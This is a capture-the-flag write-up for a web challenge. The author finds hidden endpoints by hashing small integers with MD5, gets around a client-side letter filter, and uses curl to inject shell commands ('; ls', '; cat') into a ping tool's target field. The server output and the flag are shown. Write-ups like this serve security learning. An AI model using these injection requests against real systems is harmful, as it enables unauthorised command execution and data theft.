# Monitor Breaker Writeup

So this challenge starts off with a page that has three main sections: Network Health, Performance Monitor, and System Logs. 

The Network Health button just gives a JS alert saying it's under maintenance, but the other two links actually go somewhere. I noticed the URLs for the working pages looked pretty strange, something like `/_sys/c4ca4238a0b923820dcc509a6f75849b`.

Any time I see a 32-character random string in a CTF, my first guess is MD5. I threw `c4ca4238a0b923820dcc509a6f75849b` into CrackStation and found out it's just the MD5 hash of the number `1`. The other link was the MD5 of `2`.

Since Network Health was the first button on the page, I figured its hidden path was probably the MD5 of `0`. I hashed `0` and got `cfcd208495d565ef66e7dff9f98764da`. 

I navigated to `/_sys/cfcd208495d565ef66e7dff9f98764da` and bingo! It took me to a hidden network ping tool.

When I tried typing something like `127.0.0.1; ls` to check for basic command injection, the input box wouldn't let me type letters. I checked the page source and saw a script doing this:
```javascript
targetInput.value = targetInput.value.replace(/[a-zA-Z]/g, '');
```

Classic mistake—it's only checking on the client side. Since the backend probably isn't checking, we can just bypass the browser entirely. I popped open my terminal and used curl (you could also use Burp Suite to intercept it):

```bash
curl -X POST https://monitor-breaker-[YOUR-INSTANCE].ctf.ritsec.club/_sys/cfcd208495d565ef66e7dff9f98764da \
  -d "target=127.0.0.1; ls" \
  -d "command_type=ping"
```

The server came back with the folder contents:
```text
app.py
flag-9d444ad0f475b52e79a1713f25646dce.txt
requirements.txt
templates
```

Awesome, we have RCE. Now I just sent one more request to read the flag file:

```bash
curl -X POST https://monitor-breaker-[YOUR-INSTANCE].ctf.ritsec.club/_sys/cfcd208495d565ef66e7dff9f98764da \
  -d "target=127.0.0.1; cat flag-9d444ad0f475b52e79a1713f25646dce.txt" \
  -d "command_type=ping"
```

And the flag popped right out:
`RS{1_br0k3_17_e6ebced80740d006889f26ceeeee666b}`